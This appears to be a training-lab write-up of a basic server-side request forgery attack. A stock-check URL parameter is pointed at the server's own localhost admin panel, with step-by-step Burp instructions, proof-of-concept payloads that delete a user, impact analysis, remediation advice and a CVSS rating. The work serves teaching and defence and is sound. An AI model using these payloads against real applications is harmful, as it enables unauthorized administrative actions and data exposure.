# Title: Basic SSRF Against the Local Server

# **Description**

The application's stock-check feature accepts a `stockApi` URL parameter and makes a server-side HTTP request to the supplied URL, then reflects the response. The application is designed to call an internal stock service, but it performs no validation on the URL — allowing an attacker to redirect the server's outbound request to any reachable address, including the server's own loopback interface (`localhost` / `127.0.0.1`).

Because the request to `http://localhost/admin` originates from the server itself, it bypasses any network-level firewall or IP restriction that protects the admin panel from external access. The application's access control model trusts `localhost` requests implicitly — a common pattern that SSRF directly exploits.

The attack is two-stage:
1. Send an SSRF payload pointing to `http://localhost/admin` to retrieve the admin page and identify the delete-user link.
2. Send a second SSRF payload using the discovered delete URL to execute the admin action.

# **Steps to Exploit**

1. Click **Check stock** on any product page and intercept the POST request in Burp Suite.
2. Locate the `stockApi` parameter (URL-encoded). Send the request to Repeater.
3. Replace the `stockApi` value with `http://localhost/admin` (URL-encoded: `http%3A//localhost/admin`).
4. Send the request. The server fetches the admin panel and returns its HTML. Extract the delete URL for Carlos from the response (e.g., `/admin/delete?username=carlos`).
5. Send a second request with `stockApi=http://localhost/admin/delete?username=carlos`. The server issues the deletion request as localhost, and returns a `302 Found` confirming execution.

# **Proof of Concept**

**Original POST body:**

```
stockApi=http%3A%2F%2Fstock.weliketoshop.net%2F...&productId=1&storeId=1
```

**Stage 1 — SSRF to retrieve admin panel:**

```
stockApi=http%3A%2F%2Flocalhost%2Fadmin
```

**Stage 2 — SSRF to execute admin action:**

```
stockApi=http%3A%2F%2Flocalhost%2Fadmin%2Fdelete%3Fusername%3Dcarlos
```

**Server response (stage 2):**

```
HTTP/2 302 Found
Location: /admin
```

The `302` redirect confirms the deletion was processed by the internal admin handler.

**Screenshot 1 – Burp Repeater showing the `stockApi` parameter set to the localhost admin delete URL:**

![SSRF request to localhost/admin/delete](<images/Basic SSRF against the local server.png>)

**Screenshot 2 – HTTP 302 response confirming internal admin action executed:**

![302 response confirming deletion](<images/Basic SSRF against the local server-1.png>)

# **Impact**

- Attacker can reach any HTTP service running on the server's loopback interface, bypassing all external network controls.
- Admin actions (user deletion, data modification, configuration changes) can be performed without admin credentials.
- Any internal service trusting `127.0.0.1` as implicitly authorized is fully exposed.
- Can be used to enumerate internal ports and services, escalating to further internal network access.
- If the internal service exposes sensitive data in its responses, full data exfiltration is achievable through the SSRF channel.

# **Mitigation / Remediation**

1. **Validate and allowlist the `stockApi` URL**: only permit URLs matching the expected stock service hostname and path. Reject any URL pointing to `localhost`, `127.0.0.1`, `0.0.0.0`, `::1`, or internal IP ranges (RFC 1918).
2. Do not trust the source IP of a request for authorization decisions. The admin panel must enforce authentication and authorization regardless of whether the request comes from `localhost`.
3. Implement the stock check as a server-side API call to a hardcoded URL — never let the client dictate the target URL.
4. Block outbound HTTP from the web server process to the loopback interface and internal network ranges using OS-level firewall rules or egress filtering.
5. Resolve the supplied URL to an IP address and verify it is not in a disallowed range before making the request (SSRF-safe URL validation).

# **CVSS Score**

CVSS v3.1 Score: **9.1 (Critical)**
Vector: `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:N`

# **CVSS Justification**

| Metric | Value | Reasoning |
|---|---|---|
| Attack Vector | Network | Exploitable remotely via a modified POST parameter |
| Attack Complexity | Low | URL substitution is trivial; no timing or chaining prerequisites |
| Privileges Required | None | Stock check is accessible to all unauthenticated users |
| User Interaction | None | Entirely attacker-driven |
| Scope | Changed | SSRF crosses from the public-facing application into the internal admin service (different security domain) |
| Confidentiality | High | Admin panel exposes full user data; internal services may expose credentials |
| Integrity | High | Admin-level data deletion and modification executed without credentials |
| Availability | None | No denial-of-service observed |
